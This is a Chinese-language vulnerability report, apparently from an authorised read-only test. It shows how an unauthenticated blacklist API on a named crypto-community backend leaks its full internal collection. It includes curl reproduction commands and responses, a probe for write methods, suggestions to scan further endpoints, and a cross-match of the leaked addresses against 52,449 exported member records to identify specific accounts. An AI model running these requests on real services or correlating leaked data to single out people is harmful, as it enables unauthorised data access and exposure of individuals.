# nodeservice /api/blacklist 零鉴权全量读取

## 结论

`GET /api/blacklist` 无任何鉴权即可返回黑名单管理集合全量，且返回的是
MongoDB 文档原样结构（`_id` / `__v` / `createdAt` / `updatedAt`），
不是面向访客的裁剪 DTO。站点另有面向访客的单地址查询接口
`/api/blacklist/check/{address}`（只回布尔），说明集合全量读并非产品设计用途。

## 前置

- 能访问 nodeservice 域（Cloudflare 前置 nginx）
- 无需账号 / Cookie / Authorization / 签名
- 本机有代理时加 `--noproxy '*'`（走代理会拿到代理页，造成假阴性）
- 用浏览器 UA（`$ARTEX_UA`）

## 复现

### 1) 定性：一条请求拿全量

```bash
curl -sS --noproxy '*' -A "$ARTEX_UA" -D - \
  "https://nodeservice-6f80a4bbf9a5f1cb.shadowsagent.xyz/api/blacklist"
```

实测回显（节选，共 12 条 / total=12）：

```
HTTP/2 200
content-type: application/json; charset=utf-8
access-control-allow-origin: *

{"success":true,"data":[
  {"_id":"6a65f0f09abb8a9a99175bf1",
   "address":"0xbfde8d403e1b02004fbd85cc76a478eed662371a",
   "__v":0,
   "createdAt":"2026-07-26T11:35:12.014Z",
   "description":"",
   "isActive":true,
   "updatedAt":"2026-07-26T11:35:12.014Z"},
  ... 共 12 条 ...
],"total":12}
```

判据：
- HTTP 200 + `application/json`
- 顶层 `{success, data[], total}`
- 单条含 `_id` / `__v` / `createdAt` / `updatedAt` —— ORM 文档裸吐的标志

### 2) 交叉验证（证明是真实生效数据，不是占位数据）

```bash
# 集合内的地址 → true
curl -sS --noproxy '*' \
  "https://nodeservice-6f80a4bbf9a5f1cb.shadowsagent.xyz/api/blacklist/check/0xbfde8d403e1b02004fbd85cc76a478eed662371a"
# {"success":true,"isBlacklisted":true,"data":{"_id":"6a65f0f09abb8a9a99175bf1","address":"0xbfde8d40...","isActive":true,...}}

# 阴性对照：随机/占位地址 → false
curl -sS --noproxy '*' \
  "https://nodeservice-6f80a4bbf9a5f1cb.shadowsagent.xyz/api/blacklist/check/0x0000000000000000000000000000000000000001"
# {"success":true,"isBlacklisted":false,"data":null}
```

只有「真地址 true」「随机地址 false」同时成立，才能排除"接口统一返回 true"
这类假阳性。

## 为什么算"超出设计意图"而不是普通公开接口

- 前端只调用 `/api/blacklist/check/{address}`（自身地址是否被封），
  从不调用集合全量接口；
- `/api/blacklist` 无分页、无过滤、无鉴权，且返回内部字段；
- 该路径同时是管理写路由所在面。

```bash
curl -sS -i -X OPTIONS "https://nodeservice-6f80a4bbf9a5f1cb.shadowsagent.xyz/api/blacklist"
# HTTP/2 204
# access-control-allow-methods: GET,POST,PUT,DELETE,OPTIONS
# access-control-allow-headers: Content-Type,Authorization
```

→ 写方法（PUT/DELETE）预期需要 `Authorization`。只读授权下只记录"存在写面"，
**不要发写请求**。

## 业务影响 / 数据含义

- 该集合是"针对头部成员的黑名单"，而非普通访客黑名单；
- 实测 12 条地址与本地已导出的 52,449 条社区成员数据比对，12/12 命中，
  且均为 referralLevel 43–46 的高层级社区账号；
- 因此泄漏可直接反推平台风控实际处置对象与处置时间线（`createdAt` / `updatedAt`），
  并配合社区 referrals 匿名导出可用于锁定"谁在被清理"。

## 常见失败原因

| 现象 | 原因 |
|---|---|
| 404 / 空 body | nodeservice 后端域名与前端主站不同，需从前端 JS/config 中 grep 出真实基址；或 Cloudflare 未放行该 Host |
| 代理页 / 403 | 走了本地代理，改 `--noproxy '*'` 并带浏览器 UA |
| `{"success":true,"data":[],"total":0}` | 路由存在但集合为空，不等于无此漏洞；用 check 接口再确认 |
| 403 但 OPTIONS 204 | 多半是 WAF/UA 判定，不是接口鉴权 |

## 同类扩展点

同一 nodeservice 上按同样模式扫 `/api/{users,members,orders,config,admin,stats}*`
的匿名 GET：判据是「ORM 文档原样返回 + 无 total 分页 + 与面向访客的精简接口并存」。
